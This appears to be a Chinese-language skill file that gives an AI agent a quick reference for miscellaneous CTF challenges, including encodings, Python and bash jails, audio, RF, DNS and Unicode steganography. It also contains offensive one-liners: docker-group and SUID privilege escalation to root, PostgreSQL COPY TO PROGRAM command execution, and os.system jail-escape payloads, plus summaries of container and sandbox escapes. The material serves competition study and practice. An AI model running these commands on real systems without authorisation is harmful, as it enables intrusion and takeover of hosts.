---
name: ctf-misc
description: 提供用于无法清晰归入主要类别的杂项 CTF 题目的技巧。用于编码谜题、pyjail、bash jail、RF/SDR、DNS 异常、unicode 花招、深奥语言、QR 或音频谜题、约束求解、博弈论、非常规沙箱逃逸以及混合逻辑谜题。当题目主要属于 web、pwn、reverse、forensics、malware、OSINT 或 crypto 时，优先使用更具体的 skill。将本 skill 视为真正的跨类别或边缘情况题目的兜底方案，而不是默认起点。
license: MIT
compatibility: 需要基于文件系统的 agent（Claude Code 或类似工具），具备 bash、Python 3，并能访问互联网以安装工具。
allowed-tools: Bash Read Write Edit Glob Grep Task WebFetch WebSearch Skill
metadata:
  user-invocable: "false"
  author: Lukasz Jagiello
---

# CTF Misc 杂项

杂项 CTF 题目的快速参考。每项技术在本文中给出一行摘要；完整细节见配套文件。

## 前置条件

**Python 包（所有平台）：**
```bash
pip install "pwntools==4.15.0" "segno==1.6.6" z3-solver Pillow numpy requests dnslib
```

**Linux（apt）：**
```bash
apt install libzbar0 qrencode ffmpeg
```

**macOS（Homebrew）：**
```bash
brew install ffmpeg qrencode
```

**手动安装：**
- SageMath — Linux：`apt install sagemath`，macOS：`brew install --cask sage`

## 其他资源

- [pyjails.md](pyjails.md) - Python jail/沙箱逃逸技术、quine 上下文检测、受限字符 repunit 分解、func_globals 模块链遍历、受限字符集数字生成、类属性持久化、通过存储 eval 的 f-string 配置注入
- [bashjails.md](bashjails.md) - Bash jail/受限 shell 逃逸技术、HISTFILE 文件读取技巧、bash -v 详细模式、ctypes.sh 直接调用 C 库
- [encodings.md](encodings.md) - 编码、QR 码、深奥语言（esolangs）、UTF-16 花招、BCD 编码、多层自动解码、索引目录 QR 重组、多阶段 URL 编码链
- [encodings-advanced.md](encodings-advanced.md) - Verilog/HDL、格雷码循环编码、RTF 自定义标签提取、SMS PDU 解码、多编码顺序求解器、UTF-9、像素二进制编码、十六进制数独 + QR 拼装、TOPKEK、MaxiCode
- [audio.md](audio.md) - 音频隐写与信号分析：从音频通道提取摩尔斯电码并自动检测、频谱图分析、SSTV 解码、幅度包络时序分类
- [rf-sdr.md](rf-sdr.md) - RF/SDR/IQ 信号处理（QAM-16、载波恢复、定时同步）
- [dns.md](dns.md) - DNS 利用（ECS 欺骗、NSEC 遍历、IXFR、重绑定、隧道）
- [games-and-vms.md](games-and-vms.md) - WASM 修补、Roblox place 文件逆向、PyInstaller、marshal 分析、Python 环境 RCE、Z3（包括布尔逻辑门网络 SAT 求解）、K8s RBAC、浮点精度利用、通过 Python MRO 链的自定义汇编语言沙箱逃逸
- [games-and-vms-2.md](games-and-vms-2.md) - Cookie 检查点游戏暴力破解、Flask cookie 游戏状态泄露、WebSocket 游戏操纵、仅服务器时间验证绕过、De Bruijn 序列、Brainfuck 插桩、WASM 线性内存操纵
- [games-and-vms-3.md](games-and-vms-3.md) - memfd_create 打包二进制、带 HMAC 承诺-揭示和 GF(256) Nim 的多阶段加密游戏、模拟器 ROM 切换状态保持、Python marshal 代码注入、本福特定律绕过、并行连接 oracle 中继、nonogram 求解器流水线、100 囚犯问题、通过 emoji 标识符的 C 代码 jail 逃逸、BuildKit daemon 构建 secret 利用、Docker 容器逃逸、Levenshtein 距离 oracle 攻击、通过类型强制的污点分析绕过、碎纸条像素边缘重组
- [games-and-vms-4.md](games-and-vms-4.md) - 第 4 部分（2018 年代）：作为图灵完备 VM 的 XSLT、JavaScript MAX_SAFE_INTEGER 后继相等性、仅比较 DSL 中的二分搜索 oracle、通过脚本引擎超时错误的盲 SQLi、OEIS 序列查找自动化、从格式字符串约束重组 QR 码、Fibonacci 递推的矩阵快速幂、蛙跳计数的 Tribonacci、Selenium + Tesseract 动态 CAPTCHA、Brainfuck→Piet 多层 polyglot、bytebeat 合成代码识别
- [linux-privesc.md](linux-privesc.md) - Sudo 通配符参数注入（fnmatch）、为 sudoers.d 构造 pcap、monit confcheck 进程注入、Apache -d 覆盖、备份 cronjob SUID、PostgreSQL COPY TO PROGRAM RCE、PostgreSQL 备份凭据提取、NFS 共享利用、SSH Unix socket 隧道、PaperCut Print Deploy 提权、Squid 代理跳板、通过 MySQL 重置 Zabbix 管理员密码、WinSSHTerm 凭据解密
- [ctfd-navigation.md](ctfd-navigation.md) - 无浏览器下的 CTFd 平台 API 导航：检测、token 认证、题目列表、文件下载、flag 提交、记分板、提示、通知、Python 客户端类

---

## 何时切换

- 如果谜题实际上以密码学或数论为核心，切换到 `/ctf-crypto`。
- 如果题目是真正的二进制利用而非 jail、玩具 VM 或编码问题，切换到 `/ctf-pwn` 或 `/ctf-reverse`。
- 如果输入主要是一些需要先做恢复工作的文件、图像、音频或数据包捕获，切换到 `/ctf-forensics`。
- 对于 ML/AI 技术（模型攻击、对抗样本、LLM 越狱），见 `/ctf-ai-ml`。
- 如果 NodeJS 沙箱使用 **vm2**（`npm ls vm2`），通过 `Promise[@@species]` 配合 `nesting:true` 检查 **CVE-2023-37466** —— 异常处理器会逃逸上下文；完整利用链见 `ctf-web/js-sandbox`。在包含 JS 的 misc 题目中，尝试其他逃逸方式之前始终运行 `npm ls vm2` 以检测存在漏洞的 vm2。

## 快速开始命令

```bash
# File identification
file mystery_file
xxd mystery_file | head -5
python3 -c "import magic; print(magic.from_file('mystery_file'))"

# Encoding detection
python3 -c "import base64; print(base64.b64decode('<data>'))"
echo '<data>' | base64 -d
echo '<hex>' | xxd -r -p

# QR code
zbarimg qr.png
python3 -c "from pyzbar.pyzbar import decode; from PIL import Image; print(decode(Image.open('qr.png')))"

# Z3 constraint solving
python3 -c "from z3 import *; x=BitVec('x',32); s=Solver(); s.add(x^0xdead==0xbeef); s.check(); print(s.model())"

# Python jail test
python3 -c "__import__('os').system('id')"
```

## 通用技巧

- 仔细阅读所有提供的文件
- 检查文件元数据、隐藏内容、编码
- Power Automate 脚本可能隐藏 API 调用
- 在猜测多个答案时使用二分查找

## 常见编码

```bash
# Base64
echo "encoded" | base64 -d

# Base32 (A-Z2-7=)
echo "OBUWG32D..." | base32 -d

# Hex
echo "68656c6c6f" | xxd -r -p

# ROT13
echo "uryyb" | tr 'a-zA-Z' 'n-za-mN-ZA-M'
```

**按字符集识别：**
- Base64：`A-Za-z0-9+/=`
- Base32：`A-Z2-7=`（不含小写）
- Hex：`0-9a-fA-F`

详见 [encodings.md](encodings.md) 了解 Caesar 暴力破解、URL 编码及完整细节。

## IEEE-754 浮点编码（数据隐藏）

**模式（Floating）：** 数字是隐藏原始字节的 float32 值。

**关键洞察：** 32 位浮点数不过是被当作数字解释的 4 个字节。重新解释为原始字节 -> ASCII。

```python
import struct
floats = [1.234e5, -3.456e-7, ...]  # Whatever the challenge gives
flag = b''
for f in floats:
    flag += struct.pack('>f', f)
print(flag.decode())
```

**变体：** Double `'>d'`、小端 `'<f'`、混合。CyberChef 配方见 [encodings.md](encodings.md)。

## USB 鼠标 PCAP 重建

**模式（Hunt and Peck）：** USB HID 鼠标流量捕获屏幕键盘输入。使用 USB-Mouse-Pcap-Visualizer，提取点击坐标（下降沿），对相对增量做 cumsum 得到绝对位置，叠加到 OSK 图像上。

## 文件类型检测

```bash
file unknown_file
xxd unknown_file | head
binwalk unknown_file
```

## 归档解压

```bash
7z x archive.7z           # Universal
tar -xzf archive.tar.gz   # Gzip
tar -xjf archive.tar.bz2  # Bzip2
tar -xJf archive.tar.xz   # XZ
```

### 嵌套归档脚本
```bash
while f=$(ls *.tar* *.gz *.bz2 *.xz *.zip *.7z 2>/dev/null|head -1) && [ -n "$f" ]; do
    7z x -y "$f" && rm "$f"
done
```

## 二维码

```bash
zbarimg qrcode.png       # Decode
qrencode -o out.png "data"
```

**MaxiCode 条形码：** 六边形二维条码，中心为牛眼图案；由于标准 QR 解码器会失败，使用 `zxing`（Java）解码。见 [encodings-advanced.md](encodings-advanced.md#maxicode-2d-barcode-decoding-csaw-ctf-2016)。

**TOPKEK 编码：** CTF 专用二进制编码，其中 `KEK=0`、`TOP=1`，`!` 后缀 = 重复次数。见 [encodings-advanced.md](encodings-advanced.md#topkek-binary-encoding-hack-the-vote-2016)。

详见 [encodings.md](encodings.md) 了解 QR 结构、修复技术、分块重组（结构变体和索引目录变体）以及多阶段 URL 编码链。

## 音频题目

```bash
# Spectrogram (hidden text/images in frequency domain)
sox audio.wav -n spectrogram -o spec.png
sox audio.wav -n spectrogram -o spec.png -x 2048 -y 1025  # higher resolution

# Channel inspection (identify stereo vs mono, sample rate, bit depth)
python3 -c "import wave; w=wave.open('audio.wav'); print(f'channels={w.getnchannels()}, rate={w.getframerate()}, width={w.getsampwidth()}')"

# SSTV (Slow Scan TV decoder)
qsstv                          # GUI - play audio + use pulseaudio loopback
```

**摩尔斯电码提取：** WAV 文件中摩尔斯哔声隐藏在某一个音频通道上。分离立体声交织通道（L=偶数索引，R=奇数索引），通过峰均包络比自动检测摩尔斯通道（哔声通道 = 由响亮/静音交替导致的高比值），计算 RMS 包络（50ms 窗口），阈值分割哔声，按持续时间分类：点（约 100–150ms）与划（约 250–350ms），然后使用间隔时序（短间隔 = 字符内，长间隔 = 字符间）分组为摩尔斯字符。完整自动检测提取脚本见 [audio.md](audio.md#morse-code-in-audio-channel)。

**DTMF（电话键盘音）：** 双音多频信号解码为数字，然后通过多击键盘映射为字母。见 [encodings-advanced.md](encodings-advanced.md#dtmf-audio-with-multi-tap-phone-keypad-decoding-h4ckc0n-2017)。

**音符隐写：** 音符对通过音阶度映射编码 nibble。见 [encodings-advanced.md](encodings-advanced.md#music-note-interval-steganography-defcamp-2017)。

详见 [audio.md](audio.md) 了解完整的音频分析技术。

## RF / SDR / IQ 信号处理

详见 [rf-sdr.md](rf-sdr.md) 了解完整细节（IQ 格式、QAM-16 解调、载波/定时恢复）。

**速查：**
- **cf32**：`np.fromfile(path, dtype=np.complex64)` | **cs16**：int16 reshape(-1,2) | **cu8**：RTL-SDR 原始
- 星座图中的圆环 = 恒定频率偏移；螺旋 = 漂移的频率 + 增益不稳定
- DD 载波恢复存在 4 重模糊性 —— 尝试 0/90/180/270 旋转

## pwntools 交互

```python
from pwn import *

r = remote('host', port)
r.recvuntil(b'prompt: ')
r.sendline(b'answer')
r.interactive()
```

## Python Jail 速查

- **Oracle 模式：** `L()` = 长度，`Q(i,x)` = 比较，`S(guess)` = 提交。线性或二分搜索。
- **Walrus 绕过：** `(abcdef := "new_chars")` 重新赋值约束变量
- **装饰器绕过：** `@__import__` + `@func.__class__.__dict__[__name__.__name__].__get__` 用于无调用、无引号逃逸
- **字符串拼接：** `open(''.join(['fl','ag.txt'])).read()` 用于 `+` 被禁用时

完整技术见 [pyjails.md](pyjails.md)。

## Z3 / 约束求解

```python
from z3 import *
flag = [BitVec(f'f{i}', 8) for i in range(FLAG_LEN)]
s = Solver()
# Add constraints, check sat, extract model
```

详见 [games-and-vms.md](games-and-vms.md) 了解 YARA 规则、作为约束的类型系统、布尔逻辑门网络 SAT 求解。

## 哈希识别

MD5：`0x67452301` | SHA-256：`0x6a09e667` | MurmurHash64A：`0xC6A4A7935BD1E995`

## SHA-256 长度扩展攻击

MAC = `SHA-256(SECRET || msg)` 且已知 msg/hash -> 通过 `hlextend` 伪造有效的 MAC。存在漏洞：SHA-256、MD5、SHA-1。不适用：HMAC、SHA-3。

```python
import hlextend
sha = hlextend.new('sha256')
new_data = sha.extend(b'extension', b'original_message', len_secret, known_hash_hex)
```

## 技术速查

- **PyInstaller：** `pyinstxtractor.py packed.exe`。操作码重映射见 [games-and-vms.md](games-and-vms.md)。
- **Marshal：** `marshal.load(f)` 然后 `dis.dis(code)`。见 [games-and-vms.md](games-and-vms.md)。
- **Python 环境 RCE：** `PYTHONWARNINGS=ignore::antigravity.Foo::0` + `BROWSER="cmd"`。见 [games-and-vms.md](games-and-vms.md)。
- **WASM 修补：** `wasm2wat` -> 翻转 minimax -> `wat2wasm`。见 [games-and-vms.md](games-and-vms.md)。
- **浮点精度：** 大的乘数会把 FP 误差放大为可利用的分数。见 [games-and-vms.md](games-and-vms.md)。
- **K8s RBAC 绕过：** SA token -> 冒充 -> hostPath 挂载 -> 读取 secrets。见 [games-and-vms.md](games-and-vms.md)。
- **Cookie 检查点：** 猜测前保存会话 cookie，失败时恢复，以在不重置的情况下暴力破解。见 [games-and-vms-2.md](games-and-vms-2.md)。
- **Flask cookie 游戏状态：** `flask-unsign -d -c '<cookie>'` 解码未签名的 Flask 会话，泄露游戏答案。见 [games-and-vms-2.md](games-and-vms-2.md)。
- **WebSocket 传送：** 在控制台修改 `player.x`/`player.y`，调用验证函数。见 [games-and-vms-2.md](games-and-vms-2.md)。
- **仅时间验证：** 开始会话，`time.sleep(required_seconds)`，提交获胜。见 [games-and-vms-2.md](games-and-vms-2.md)。
- **Quine 上下文检测：** 双重用途 quine，会打印自身（通过验证）并通过 globals 门仅在服务器进程中运行 payload。见 [pyjails.md](pyjails.md)。
- **Repunit 分解：** 将目标整数分解为 repunit（1, 11, 111, ...）之和，仅使用 2 个字符（`1` 和 `+`）以适配受限 eval。见 [pyjails.md](pyjails.md)。
- **De Bruijn 序列：** B(k, n) 包含全部 k^n 个可能的 n 长度字符串作为子串；追加前 n-1 个字符以线性化。见 [games-and-vms-2.md](games-and-vms-2.md)。
- **Brainfuck 插桩：** 对 BF 解释器插桩以跟踪磁带单元，通过验证单元逐字符暴力破解 flag。见 [games-and-vms-2.md](games-and-vms-2.md)。
- **WASM 内存操纵：** 在运行时修补 WASM 线性内存，直接设置游戏状态变量，绕过游戏逻辑。见 [games-and-vms-2.md](games-and-vms-2.md)。
- **Lua 沙箱逃逸：** 绕过 `load()`/`os.execute()` 过滤器，通过 `os["execute"]` 表索引或 `loadstring` 别名。见 [games-and-vms.md](games-and-vms.md#lua-sandbox-escape-via-function-name-injection-csaw-ctf-2016)。
- **通过 emoji + gadget 嵌入的 C 代码 jail：** 当 C 中只允许 emoji 和标点时，使用 `(😃==😃)` 作为常量 1，构造整数，将 gadget 嵌入 `add eax, imm32` 常量，跳转到 offset+1 执行 shellcode 原语。见 [games-and-vms-3.md](games-and-vms-3.md#c-code-jail-escape-via-emoji-identifiers-and-gadget-embedding-midnight-flag-2026)。
- **模拟器 ROM 切换：** `/load` 替换 ROM 但保留 CPU 状态（寄存器、RAM、PC）。在特定 PC 处切换 ROM，将某个 ROM 的 INIT 与另一个 ROM 的显示指令组合 → 读取受保护内存。见 [games-and-vms-3.md](games-and-vms-3.md#emulator-rom-switching-state-preservation-bsidessf-2026)。
- **BuildKit daemon 利用：** 暴露的 BuildKit gRPC 允许嵌套 `buildctl build` 并使用 `--mount=type=secret` 读取构建 secret。两阶段 Dockerfile：安装 buildctl → 提交挂载 flag secret 的嵌套构建。见 [games-and-vms-3.md](games-and-vms-3.md#buildkit-daemon-exploitation-for-build-secrets-bsidessf-2026)。
- **Docker 容器逃逸：** 通过主机设备挂载的特权逃逸、docker.sock socket 逃逸、CAP_SYS_ADMIN cgroup release_agent、通过 /proc 和 overlayfs 的容器信息泄露。见 [games-and-vms-3.md](games-and-vms-3.md#docker-container-escape-techniques)。
- **通过类型强制绕过污点分析：** 在带保密/污点系统的自定义类 ML 语言中，if 表达式的保密性取决于返回类型而非条件 —— 将带副作用的函数强制转换为私有类型，通过公共可变引用泄露私有数据。见 [games-and-vms-3.md](games-and-vms-3.md#taint-analysis-bypass-in-custom-language-via-type-coercion-plaidctf-2018)。
- **碎纸条像素边缘重组：** 将每条纸条的左右边缘编码为二进制位掩码（暗=1），使用 XOR + popcount Hamming 距离，按最小边缘距离贪心放置纸条，实现亚秒级重组。见 [games-and-vms-3.md](games-and-vms-3.md#shredded-document-pixel-edge-reassembly-under-time-pressure-nuit-du-hack-ctf-2018)。
- **通过存储 eval 的 f-string 配置注入：** 将 payload 存储为配置值，创建名为 `eval(stored_key)` 的键 —— f-string 渲染时会求值键名表达式，触发 RCE。见 [pyjails.md](pyjails.md#python-f-string-config-injection-via-stored-eval-inshack-2018)。
- **十六进制数独 + QR 拼装：** 4 个 QR 码编码 16x16 十六进制数独的四个象限；解出网格，沿对角线读取为十六进制对 → ASCII flag。见 [encodings-advanced.md](encodings-advanced.md#hexadecimal-sudoku--qr-assembly-bsidessf-2026)。
- **Z3 布尔门网络 SAT 求解：** 产品密钥验证为 125 个输入位上的 250 个布尔门（AND/OR/XOR/NOT）。将每个门建模为 Z3 约束，要求所有输出为 True，可在毫秒级求解。见 [games-and-vms.md](games-and-vms.md#z3-sat-solving-for-boolean-logic-gate-networks-bsidessf-2026)。

## 3D 打印机视频喷头跟踪（LACTF 2026）

**模式（flag-irl）：** 3D 打印机打印铭牌的视频。Flag 就是打印出的文本。

**技术：** 从视频帧跟踪喷头 X/Y 位置，筛选打印移动（仅顶层/文本层），绘制二维直方图以显现字母形状：
```python
# 1. Identify text layer frames (e.g., frames 26100-28350)
# 2. Track print head X position (physical X-axis)
# 3. Track bed X position (physical Y-axis from camera angle)
# 4. Filter for moves with extrusion (head moving while printing)
# 5. Plot as 2D scatter/histogram -> letters appear
```

## Discord API 枚举（0xFun 2026）

Flag 隐藏在 Discord 元数据中（角色、动态 emoji、embeds）。调用 `/ctf-osint` 获取 Discord API 枚举技术和代码（见 ctf-osint 中的 social-media.md）。

---

## SUID 二进制利用（0xFun 2026）

```bash
# Find SUID binaries
find / -perm -4000 2>/dev/null

# Cross-reference with GTFObins
# xxd with SUID: xxd flag.txt | xxd -r
# vim with SUID: vim -c ':!cat /flag.txt'
```

**参考：** https://gtfobins.github.io/

---

## Linux 提权快速检查

```bash
# GECOS field passwords
cat /etc/passwd  # Check 5th colon-separated field

# ACL permissions
getfacl /path/to/restricted/file

# Sudo permissions
sudo -l

# Docker group membership (instant root)
id | grep -q docker && docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh
```

## Docker 组提权（H7CTF 2025）

处于 `docker` 组的用户可以将主机文件系统挂载进容器并 chroot 进入，从而获得 root 访问权限。

```bash
# Check group membership
id  # Look for "docker" in groups

# Mount host root filesystem and chroot
docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh

# Now running as root on the host filesystem
cat /root/flag.txt
```

**关键洞察：** Docker 组成员身份等同于 root 访问。`docker` CLI socket（`/var/run/docker.sock`）允许创建挂载整个主机文件系统的特权容器。

**参考：** https://gtfobins.github.io/gtfobins/docker/

## Sudo 通配符参数注入（Dump HTB）

Sudo 的 `fnmatch()` 会跨参数边界匹配 `*`。向受限制命令中注入额外标志（`-Z root`、`-r`、第二个 `-w`）。构造嵌入了有效 sudoers 条目的 pcap —— 与 cron 的严格解析器不同，sudo 的解析器能从二进制垃圾中恢复。见 [linux-privesc.md](linux-privesc.md#sudo-wildcard-parameter-injection-via-fnmatch-dump-htb)。

## Monit 进程命令行注入（Zero HTB）

root 的 monit 脚本使用 `pgrep -lfa` 提取进程命令行，然后执行修改后的版本。通过 `perl -e '$0 = "..."'` 创建带注入标志的伪造进程。Apache `-d` 后出现者覆盖 ServerRoot；`-E` 捕获错误输出。`Include /root/flag` 会导致解析错误，从而泄露文件内容。见 [linux-privesc.md](linux-privesc.md#monit-confcheck-process-command-line-injection-zero-htb)。

## PostgreSQL RCE 与文件读取（Slonik HTB）

`COPY (SELECT '') TO PROGRAM 'cmd'` 以 postgres 身份执行 OS 命令。`pg_read_file('/path')` 读取文件。从 `pg_basebackup` 归档中提取凭据（`global/1260` = `pg_authid`）。SSH 隧道到 Unix socket：`ssh -fNL 25432:/var/run/postgresql/.s.PGSQL.5432`。见 [linux-privesc.md](linux-privesc.md#postgresql-copy-to-program-rce-slonik-htb)。

## 备份 cronjob SUID 滥用（Slonik HTB）

复制目录的 root cronjob 会保留 SUID 位但将所有权改为 root。在源目录放置 SUID bash → 备份将其复制为 root 所有的 SUID。使用 `bash -p` 执行。见 [linux-privesc.md](linux-privesc.md#backup-cronjob-suid-abuse-slonik-htb)。

## PaperCut Print Deploy 提权（Bamboo HTB）

root 进程从用户拥有的目录运行脚本。修改 `server-command`，通过 Mobility Print API 刷新触发。见 [linux-privesc.md](linux-privesc.md#papercut-print-deploy-privilege-escalation-bamboo-htb)。

---

## CTFd 平台导航（无浏览器）

检测 CTFd（`curl -s "$CTF_URL/api/v1/" | head -5`）并通过 API 交互。**向用户询问其 API token**（CTFd Settings > Access Tokens）—— 默认不提供。然后对所有请求使用 `Authorization: Token $CTF_TOKEN` 头。

```bash
export CTF_URL="https://ctf.example.com" CTF_TOKEN="ctfd_your_token_here"
curl -s -H "Authorization: Token $CTF_TOKEN" "$CTF_URL/api/v1/challenges" | jq -r '.data[] | "\(.id)\t\(.value)pts\t\(.category)\t\(.name)"'
curl -s -X POST -H "Authorization: Token $CTF_TOKEN" -H "Content-Type: application/json" "$CTF_URL/api/v1/challenges/attempt" -d "{\"challenge_id\": $CID, \"submission\": \"flag{...}\"}"
```

详见 [ctfd-navigation.md](ctfd-navigation.md) 了解完整工作流、Python 客户端类、会话登录、提示、通知、文件下载和故障排除。

---

## 实用单行命令

```bash
grep -rn "flag{" .
strings file | grep -i flag
python3 -c "print(int('deadbeef', 16))"
```

## 键盘移位密码

**模式（Frenzy）：** 字符在 QWERTY 键盘布局上向左/右移位。

**识别：** dCode Cipher Identifier 提示 "Keyboard Shift Cipher"

**解码：** 使用 [dCode Keyboard Shift Cipher](https://www.dcode.fr/keyboard-shift-cipher) 的自动模式。

## 猪圈密码 / 共济会密码

**模式（Working For Peanuts）：** 根据网格位置表示字母的几何符号。

**识别：** 有棱角/几何形状的符号，题目提到 "Peanuts" 漫画（Charlie Brown）、"dusty looking crypto"

**解码：** 将符号映射到猪圈密码网格位置，或使用在线解码器。

## 数值数据列中的 ASCII

**模式（Cooked Books）：** CSV/电子表格中的数值（48-126）是 ASCII 字符码。

```python
import csv
with open('data.csv') as f:
    reader = csv.DictReader(f)
    flag = ''.join(chr(int(row['Times Borrowed'])) for row in reader)
print(flag)
```

**CyberChef：** 使用 "From Decimal" 配方，换行符作为分隔符。

## 源代码中的后门检测

**模式（Rear Hatch）：** 隐藏的命令前缀触发 `system()` 调用。

**常见模式：**
- `strncmp(input, "exec:", 5)` -> 运行 `system(input + 5)`
- 十六进制编码的比较字符串：`\x65\x78\x65\x63\x3a` = "exec:"
- 维护/管理函数中的隐藏条件

## DNS 利用技术

详见 [dns.md](dns.md) 了解完整细节（ECS 欺骗、NSEC 遍历、IXFR、重绑定、隧道）。

**速查：**
- **ECS 欺骗**：`dig @server flag.example.com TXT +subnet=10.13.37.1/24` - 尝试 leet-speak IP（1337）
- **NSEC 遍历**：沿 NSEC 链枚举 DNSSEC 区域
- **IXFR**：当 AXFR 被阻断时使用 `dig @server domain IXFR=0`
- **DNS 重绑定**：低 TTL 交替解析以绕过同源策略
- **DNS 隧道**：通过子域名查询或 TXT 响应外泄数据

## Unicode 隐写

### 变体选择符补充（U+E0100-U+E01EF）
**模式（Seen & emoji，Nullcon 2026）：** 不可见的 Variation Selector Supplement 字符通过码点偏移编码 ASCII。

```python
# Extract hidden data from variation selectors after visible character
data = open('README.md', 'r').read().strip()
hidden = data[1:]  # Skip visible emoji character
flag = ''.join(chr((ord(c) - 0xE0100) + 16) for c in hidden)
```

**检测：** 字符看起来不可见但长度非零。用 `[hex(ord(c)) for c in text]` 检查 —— 查找 `0xE0100-0xE01EF` 或 `0xFE00-0xFE0F` 范围内的码点。

### Unicode Tags 区块（U+E0000-U+E007F）（UTCTF 2026）

**模式（Hidden in Plain Sight）：** 嵌入 URL、文件名或文本中的不可见 Unicode Tag 字符。每个 tag 码点通过减去 `0xE0000` 直接映射到一个 ASCII 字符。URL 编码为 4 字节 UTF-8 序列（`%F3%A0%81%...`）。

```python
import urllib.parse

url = "https://example.com/page#Title%20%F3%A0%81%B5%F3%A0%81%B4...Visible%20Text"
decoded = urllib.parse.unquote(urllib.parse.urlparse(url).fragment)

flag = ''.join(
    chr(ord(ch) - 0xE0000)
    for ch in decoded
    if 0xE0000 <= ord(ch) <= 0xE007F
)
print(flag)
```

**关键洞察：** Unicode Tags（U+E0001-U+E007F）与 ASCII 呈 1:1 对应 —— 减去 `0xE0000` 即可恢复原字符。它们在大多数字体中渲染为零宽不可见字形。与 Variation Selectors（U+E0100+）不同，它们的偏移计算更简单，并且会出现在 URL fragment、题目标题或文件名中，这些文本看起来正常但字节长度异常偏长。

**检测：** 文本或 URL 的字节长度超出预期。以 `%F3%A0%80` 或 `%F3%A0%81` 开头的百分号编码序列。Python：`any(0xE0000 <= ord(c) <= 0xE007F for c in text)`。

## UTF-16 字节序反转

**模式（endians）：** 文本 "变成了日语" —— 由 UTF-16 字节序不匹配导致的乱码。

```python
# If encoded as UTF-16-LE but decoded as UTF-16-BE:
fixed = mojibake.encode('utf-16-be').decode('utf-16-le')
```

**识别：** CJK 字符，题目提到 "translation" 或 "endian"。详见 [encodings.md](encodings.md)。

## 密码识别工作流

1. **ROT13** - 题目提到 "ROT"，文本看起来像乱码英语
2. **Base64** - `A-Za-z0-9+/=`，标题暗示 "64"
3. **Base32** - `A-Z2-7=` 仅大写
4. **Atbash** - 标题暗示（Abash/Atbash），保留空格，1:1 替换
5. **Pigpen** - 网格上的几何符号
6. **Keyboard Shift** - 文本看起来像相邻按键被按下
7. **Substitution** - 适用频率分析

**自动识别：** [dCode Cipher Identifier](https://www.dcode.fr/cipher-identifier)

## 受限 shell 文件读取的 HISTFILE 技巧（BCTF 2016）

无需 cat/less/head 读取文件：`HISTFILE=/flag /bin/bash && history`，或 `bash -v flag.txt`（verbose 模式打印行），或使用 `ctypes.sh` 的 `dlcall` 直接调用 C 库。见 [bashjails.md](bashjails.md#histfile-trick-for-restricted-shell-file-reads-bctf-2016)。

## Levenshtein 距离 Oracle 攻击（SunshineCTF 2016）

Oracle 返回猜测与秘密之间的编辑距离。从空字符串确定长度，从重复的单字符确定存在的字符，二分搜索位置。O(n log n) 次查询。见 [games-and-vms-3.md](games-and-vms-3.md#levenshtein-distance-oracle-attack-sunshinectf-2016)。

## SECCOMP 高位文件描述符绕过（33C3 CTF 2016）

`close(0x8000000000000002)` 通过 64 位 SECCOMP 检查（≠ 2）但内核截断为 32 位（== 2），关闭 fd 2。下一个 `open()` 返回 fd 2 用于任意文件。BPF 过滤器与内核之间的类型宽度不匹配。见 [games-and-vms-3.md](games-and-vms-3.md#seccomp-bypass-via-high-bit-file-descriptor-trick-33c3-ctf-2016)。

## 通过 Python3 逃逸 rvim Jail（BKP 2017）

`rvim` 阻止 `:!`，但 `:python3 import os; os.system("cmd")` 执行任意命令。用 `:version` 检查 `+python3`/`+lua`/`+ruby`。见 [games-and-vms-3.md](games-and-vms-3.md#rvim-jail-escape-via-custom-vimrc-with-python3-execution-bkp-2017)。
